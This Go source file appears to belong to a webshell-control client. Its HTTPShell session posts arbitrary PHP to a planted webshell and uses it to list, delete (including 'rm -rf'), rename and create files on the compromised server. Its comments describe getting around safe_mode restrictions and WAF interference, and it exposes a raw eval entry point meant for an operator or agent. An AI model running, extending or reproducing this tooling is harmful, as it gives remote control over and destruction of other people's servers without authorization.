package session

import (
	"context"
	"encoding/base64"
	"fmt"
	"net/url"
	"strings"
	"time"
)

// FsEntry 是 PHP 原生目录列表的一行（不依赖目标 shell）。
type FsEntry struct {
	Name  string `json:"name"`
	IsDir bool   `json:"is_dir"`
	Size  int64  `json:"size"`
}

// PHPNative 返回该会话能否用 PHP 文件函数完成列目录/文件操作（不经过 shell）。
// safe_mode 目标上 shell 执行常被 safe_mode_exec_dir 拦截，但 PHP 函数仍可用。
func (s *HTTPShell) PHPNative() bool { return s.isPHP() && s.enc == nil }

// phpEval 执行一段 PHP 代码并取回哨兵之间的输出。代码里不要带 <?php / ?>。
func (s *HTTPShell) phpEval(ctx context.Context, code string, timeout time.Duration) (string, error) {
	if !s.PHPNative() {
		return "", opError("eval", "该会话不是 PHP 代码执行型马")
	}
	code = strings.TrimSpace(code)
	for _, tag := range []string{"<?php", "<?", "?>"} {
		code = strings.ReplaceAll(code, tag, "")
	}
	m := newSentinel()
	payload := `echo "` + m.start + `";` + code + "\n" + `echo "\n` + m.end + `";`
	body, err := s.post(ctx, url.Values{s.password: {payload}}, timeout)
	if err != nil {
		return "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", opError("eval", "PHP 代码回显缺失哨兵（代码可能有致命错误或被 WAF 改写）。回显摘要: %q", excerpt(body, 300))
	}
	return strings.Trim(out, "\r\n"), nil
}

// EvalPHP 是 session_eval 工具的驱动入口：直接 eval 操作员/agent 提供的 PHP 代码。
func (s *HTTPShell) EvalPHP(ctx context.Context, code string, timeout time.Duration) (string, error) {
	if strings.TrimSpace(code) == "" {
		return "", opError("eval", "code 为空")
	}
	return s.phpEval(ctx, code, timeout)
}

// ListDir 用 PHP scandir/stat 列目录（不依赖 shell），按 base64 名字+类型+大小回传。
func (s *HTTPShell) ListDir(ctx context.Context, path string) ([]FsEntry, error) {
	if !s.PHPNative() {
		return nil, opError("list", "该会话不支持 PHP 原生列目录")
	}
	path = strings.TrimSpace(path)
	if path == "" {
		return nil, opError("list", "path 为空")
	}
	code := `$d=base64_decode("` + b64e([]byte(path)) + `");$r="";` +
		`if(@is_dir($d)){$h=@opendir($d);if($h){while(($f=@readdir($h))!==false){if($f==="."||$f==="..")continue;$p=$d."/".$f;$r.=base64_encode($f)."\t".(@is_dir($p)?"1":"0")."\t".(int)@filesize($p)."\n";}@closedir($h);}}else{$r="NODIR";}` +
		`echo $r;`
	out, err := s.phpEval(ctx, code, 30*time.Second)
	if err != nil {
		return nil, err
	}
	if strings.TrimSpace(out) == "NODIR" {
		return nil, opError("list", "目录不存在或不可读: %s", path)
	}
	entries := make([]FsEntry, 0, 32)
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimRight(line, "\r")
		if line == "" {
			continue
		}
		parts := strings.Split(line, "\t")
		if len(parts) != 3 {
			continue
		}
		name, derr := base64.StdEncoding.DecodeString(parts[0])
		if derr != nil {
			continue
		}
		var size int64
		_, _ = fmt.Sscan(parts[2], &size)
		entries = append(entries, FsEntry{Name: string(name), IsDir: parts[1] == "1", Size: size})
	}
	return entries, nil
}

// phpFileAction 执行一个文件操作 PHP 片段，OK/FAIL 作为结果标记。
func (s *HTTPShell) phpFileAction(ctx context.Context, code string, timeout time.Duration) error {
	out, err := s.phpEval(ctx, code, timeout)
	if err != nil {
		return err
	}
	if strings.Contains(out, "FAIL") {
		return opError("file", "目标拒绝该操作（权限/路径/只读）")
	}
	if !strings.Contains(out, "OK") {
		return opError("file", "操作结果异常: %q", excerpt(out, 120))
	}
	return nil
}

// DeleteFile 删除文件或空目录。PHP 马走 unlink/rmdir；其它马走 shell。
func (s *HTTPShell) DeleteFile(ctx context.Context, path string) error {
	path = strings.TrimSpace(path)
	if path == "" {
		return opError("file", "path 为空")
	}
	if s.PHPNative() {
		code := `$p=base64_decode("` + b64e([]byte(path)) + `");` +
			`if(@is_dir($p)){$r=@rmdir($p);}else{$r=@unlink($p);}echo $r?"OK":"FAIL";`
		return s.phpFileAction(ctx, code, 30*time.Second)
	}
	var cmd string
	if s.platform == "windows" {
		cmd = `if exist "` + path + `" (del /f /q "` + path + `" & rmdir /s /q "` + path + `" & echo ARTEX_OK) else (echo ARTEX_FAIL)`
	} else {
		cmd = "rm -rf -- " + shellQuote(path) + " && echo ARTEX_OK || echo ARTEX_FAIL"
	}
	return s.shellFileAction(ctx, cmd, path)
}

// RenameFile 重命名/移动文件或目录。
func (s *HTTPShell) RenameFile(ctx context.Context, from, to string) error {
	from, to = strings.TrimSpace(from), strings.TrimSpace(to)
	if from == "" || to == "" {
		return opError("file", "from/to 为空")
	}
	if s.PHPNative() {
		code := `$a=base64_decode("` + b64e([]byte(from)) + `");$b=base64_decode("` + b64e([]byte(to)) + `");echo @rename($a,$b)?"OK":"FAIL";`
		return s.phpFileAction(ctx, code, 30*time.Second)
	}
	var cmd string
	if s.platform == "windows" {
		cmd = `move /y "` + from + `" "` + to + `" >nul && echo ARTEX_OK || echo ARTEX_FAIL`
	} else {
		cmd = "mv -- " + shellQuote(from) + " " + shellQuote(to) + " && echo ARTEX_OK || echo ARTEX_FAIL"
	}
	return s.shellFileAction(ctx, cmd, from)
}

// Mkdir 递归创建目录。
func (s *HTTPShell) Mkdir(ctx context.Context, path string) error {
	path = strings.TrimSpace(path)
	if path == "" {
		return opError("file", "path 为空")
	}
	if s.PHPNative() {
		code := `$p=base64_decode("` + b64e([]byte(path)) + `");echo @mkdir($p,0755,true)?"OK":"FAIL";`
		return s.phpFileAction(ctx, code, 30*time.Second)
	}
	var cmd string
	if s.platform == "windows" {
		cmd = `mkdir "` + path + `" 2>nul & echo ARTEX_OK`
	} else {
		cmd = "mkdir -p -- " + shellQuote(path) + " && echo ARTEX_OK || echo ARTEX_FAIL"
	}
	return s.shellFileAction(ctx, cmd, path)
}

// shellFileAction 执行 shell 文件操作并检查标记。
func (s *HTTPShell) shellFileAction(ctx context.Context, cmd, label string) error {
	out, _, err := s.Exec(ctx, cmd, 30*time.Second)
	if err != nil {
		return err
	}
	if strings.Contains(out, "ARTEX_FAIL") {
		return opError("file", "目标拒绝该操作: %s", label)
	}
	if !strings.Contains(out, "ARTEX_OK") {
		return opError("file", "操作结果异常: %q", excerpt(out, 120))
	}
	return nil
}
